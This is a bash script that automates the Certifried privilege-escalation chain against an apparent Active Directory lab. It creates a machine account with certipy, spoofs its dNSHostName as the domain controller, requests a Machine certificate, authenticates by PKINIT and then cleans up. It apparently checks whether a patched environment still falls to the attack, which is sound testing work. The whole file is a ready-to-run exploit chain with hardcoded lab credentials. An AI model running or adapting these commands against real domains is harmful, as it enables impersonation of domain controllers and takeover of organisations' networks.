#!/bin/bash
# 35-707.sh - Certifried on the patched pair, same account update path as 587.
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10
A=(-u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip $D -ns $D)
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0 MAQ readback"
bloodyAD --host $D -d lab.local -u alice -p 'P@ssw0rd-alice' get object 'DC=lab,DC=local' --attr ms-DS-MachineAccountQuota 2>&1 | tee maq.txt

say "1 create machine account (same path as 587)"
certipy account create "${A[@]}" -user 'PWNED35$' -pass 'MachinePass123!' 2>&1 | tee create.txt

say "2 same update path: set dNSHostName to dc01.lab.local"
certipy account update "${A[@]}" -user 'PWNED35$' -dns dc01.lab.local 2>&1 | tee update.txt

say "3 independent SPN readback"
certipy account read "${A[@]}" -user 'PWNED35$' 2>&1 | tee readback.txt

say "4 Machine template request as the new account"
certipy req -u 'PWNED35$@lab.local' -p 'MachinePass123!' -dc-ip $D -ns $D \
  -target 10.0.0.11 -ca LAB-CA01-CA -template Machine -out pwned35 2>&1 | tee req.txt

say "5 PKINIT as the machine account"
certipy auth -pfx pwned35.pfx -dc-ip $D -ns $D 2>&1 | tee auth.txt

say "6 machine account delete (confirmation piped)"
printf 'y\n' | certipy account delete "${A[@]}" -user 'PWNED35$' 2>&1 | tee delete.txt

say "7 delete readback"
certipy account read "${A[@]}" -user 'PWNED35$' 2>&1 | tee delete-check.txt

echo "RESULT: ROW35_707_DONE"
